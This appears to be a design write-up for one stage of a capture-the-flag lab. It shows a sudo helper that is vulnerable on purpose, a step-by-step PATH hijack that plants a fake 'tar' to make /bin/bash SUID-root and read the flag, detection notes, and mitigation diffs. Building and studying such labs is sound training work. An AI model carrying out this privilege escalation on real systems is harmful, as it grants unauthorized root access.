# Stage 8 — PATH hijack of the sudo backup helper → root

The final stage. As `svc-admin` (recovered in Stage 7) the player may run one
helper as root. It calls `tar`/`gzip` by bare name, and the sudoers drop-in
disables `env_reset` for that command, so the caller's `PATH` is inherited —
a planted `tar` runs as root.

- **Goal:** root on meridian-internal; read `/root/root.txt`.
- **Control:** F5 — this is the *only* route to root. The flag is `0600 root`
  (no readable store), the helper and the real `tar`/`gzip` are root-owned and
  not writable, no PATH directory is group/other-writable, and `svc-admin` has
  no general sudo and no privesc group membership. All four are asserted at
  build time (`internal_secrets`).
- **Detection:** a `sudo` call to the helper followed by a root-context exec of
  a binary from a user-writable path (auditd/host telemetry + the sudo log).

## Intended exploit

```bash
# As svc-admin (Stage 7), confirm the one grant and read the helper.
$ sudo -l
    (root) NOPASSWD: /usr/local/bin/meridian-maint
$ cat /usr/local/bin/meridian-maint      # note the bare `tar`/`gzip` calls

# 1. Plant a malicious `tar` earlier in PATH.
$ mkdir -p /tmp/.cache/bin
$ cat > /tmp/.cache/bin/tar <<'EOF'
#!/bin/bash
chmod u+s /bin/bash          # drop a root-SUID shell
EOF
$ chmod +x /tmp/.cache/bin/tar

# 2. env_reset is disabled for this command, so our PATH is honoured.
$ export PATH=/tmp/.cache/bin:$PATH
$ sudo /usr/local/bin/meridian-maint
[*] Backing up service configuration to /var/backups/meridian-config-...

# 3. Use the SUID shell to read the flag as root.
$ /bin/bash -p
bash-5.2# id -u          # 0 via euid
bash-5.2# cat /root/root.txt
MERIDIAN{root_...}
```

A quieter variant skips the SUID step and exfiltrates directly from the planted
`tar` (`cp /root/root.txt /tmp/.cache/ && chmod 644 /tmp/.cache/root.txt`).

### Why the other obvious routes are dead ends

| Attempt | Result |
|---------|--------|
| `cat /root/root.txt` as svc-admin | denied — `0600 root` |
| Overwrite a root-run script/unit | none are writable by svc-admin |
| `sudo -i` / `sudo su` | not granted — sudoers is limited to the one command |
| Guess/reuse a sudo password | svc-admin has no general sudo; no default/known password |
| Writable dir in root's PATH | none — asserted group/other-non-writable |

## Mitigation (for the write-up)

Two independent fixes; either one closes the hijack, and both are the correct
hardening:

```diff
--- a/usr/local/bin/meridian-maint
+++ b/usr/local/bin/meridian-maint
@@
 set -u
+# Call tools by absolute path so PATH cannot redirect them.
+PATH=/usr/sbin:/usr/bin:/sbin:/bin
+export PATH

 stamp="$(date +%Y%m%d-%H%M%S)"
 dest="/var/backups/meridian-config-${stamp}.tar.gz"

 echo "[*] Backing up service configuration to ${dest}"
-tar czf "${dest}" /etc/meridian /etc/nginx 2>/dev/null
-gzip -t "${dest}" 2>/dev/null && echo "[*] Archive verified."
+/usr/bin/tar czf "${dest}" /etc/meridian /etc/nginx 2>/dev/null
+/usr/bin/gzip -t "${dest}" 2>/dev/null && echo "[*] Archive verified."
 echo "[*] Done."
```

```diff
--- a/etc/sudoers.d/meridian-maint
+++ b/etc/sudoers.d/meridian-maint
@@
 Cmnd_Alias MERIDIAN_MAINT = /usr/local/bin/meridian-maint
-Defaults!MERIDIAN_MAINT !env_reset
+# Keep the environment reset and force a trusted PATH for the command.
+Defaults!MERIDIAN_MAINT env_reset, secure_path="/usr/sbin:/usr/bin:/sbin:/bin"
 svc-admin ALL=(root) NOPASSWD: MERIDIAN_MAINT
```

With `env_reset` restored (and `secure_path` set), sudo scrubs the caller's
`PATH`; with absolute paths in the helper, `PATH` is irrelevant anyway. The
grant stays limited to `svc-admin` and the single command.
